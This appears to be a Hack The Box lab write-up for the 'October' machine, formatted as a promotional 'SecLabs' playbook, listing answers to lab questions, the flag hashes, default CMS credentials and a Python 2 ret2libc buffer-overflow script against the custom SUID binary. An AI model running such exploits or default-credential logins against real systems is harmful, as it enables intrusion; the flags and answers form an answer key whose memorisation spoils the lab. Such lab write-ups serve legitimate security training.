# ⚡ SecLabs Playbook: October

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Linux-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Medium-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **October** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `October` |
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Tier** | Medium |
| **CVE(s)** | N/A |
| **Initial Entry** | Public-Facing Network Service Exploitation |
| **Escalation Path** | Local Privilege Escalation |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Public-Facing Network Service Exploitation |
| **04** | **Privilege Escalation** | Local Privilege Escalation |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

> **Assessment Query / Target Milestone:** How many TCP ports are listening on October?

* **Observed Evidence / Output:** 2

![step_01.png](./images/step_01.png)

> **Assessment Query / Target Milestone:** What is the name of the content management system responsible for the website on TCP 80?

* **Observed Evidence / Output:** OctoberCMS

![step_02.png](./images/step_02.png)

> **Assessment Query / Target Milestone:** What is the default password for the admin user on October CMS?

* **Observed Evidence / Output:** admin

![step_03.png](./images/step_03.png)

**Which of the following PHP extensions will run as PHP code and is not blocked by the CMS when doing a media upload? Choose from "php", "php4", "php5", "phtml", "ppp".**

![step_04.png](./images/step_04.png)

![step_05.png](./images/step_05.png)

![step_06.png](./images/step_06.png)

> **Assessment Query / Target Milestone:** What user is the CMS running as on October?

* **Observed Evidence / Output:** www-data 

![step_07.png](./images/step_07.png)

![step_08.png](./images/step_08.png)

> **Assessment Query / Target Milestone:** What user is the website running as?

* **Observed Evidence / Output:** www-data

![step_09.png](./images/step_09.png)

**Submit the flag located in the harry user's home directory.**

* **Observed Evidence / Output:** a2d24a662234a32f4f4db1209684052c

![step_10.png](./images/step_10.png)

> **Assessment Query / Target Milestone:** What is the full path of the file owned by root that has the SetUID permission and is custom to October?

* **Observed Evidence / Output:** /usr/local/bin/ovrflw

![step_11.png](./images/step_11.png)

> **Assessment Query / Target Milestone:** How many bytes into the user provided data that will overwrite EIP?

* **Observed Evidence / Output:** 112

![step_12.png](./images/step_12.png)

![step_13.png](./images/step_13.png)

**Submit the flag located in the root user's home directory.**

* **Observed Evidence / Output:** b22c735b4d061ec7774e3db80318c4e1

![step_14.png](./images/step_14.png)

```jsx
#!/usr/bin/env python2

import struct
import subprocess

libcBase      = 0xb75eb000
systemOffset  = 0x00040310
binShOffset   = 0x00162bac
exitAddrValue = 0xd34db33f  # TODO: replace with real exit() address

systemAddr = struct.pack("<I", libcBase + systemOffset)
exitAddr   = struct.pack("<I", exitAddrValue)
binShAddr  = struct.pack("<I", libcBase + binShOffset)

payload  = "\x90" * 112
payload += systemAddr      # RET -> system()
payload += exitAddr        # RET of system() -> exit()
payload += binShAddr       # arg to system() -> "/bin/sh"

if "\x00" in payload:
    idx = [i for i, c in enumerate(payload) if c == "\x00"]
    print "[!] Payload contains \\x00 at positions:", idx

i = 0
while True:
    i += 1
    if i % 10 == 0:
        print "Attempts:", i
    subprocess.call(["/usr/local/bin/ovrflw", payload])

```

![step_15.png](./images/step_15.png)

OctoberCMSPassword!!

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Public-Facing Network Service Exploitation** | Audit listening sockets via `ss -tulpn`, apply UFW / iptables rules, and patch daemon binaries. | `nmap -p- --open -T4 $TARGET_IP` |
| **Local Privilege Escalation** | Apply OS kernel security updates and implement centralized secret management. | `uname -r && apt-get -s upgrade | grep -i security` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Public-Facing Network Service Exploitation) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Local Privilege Escalation) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
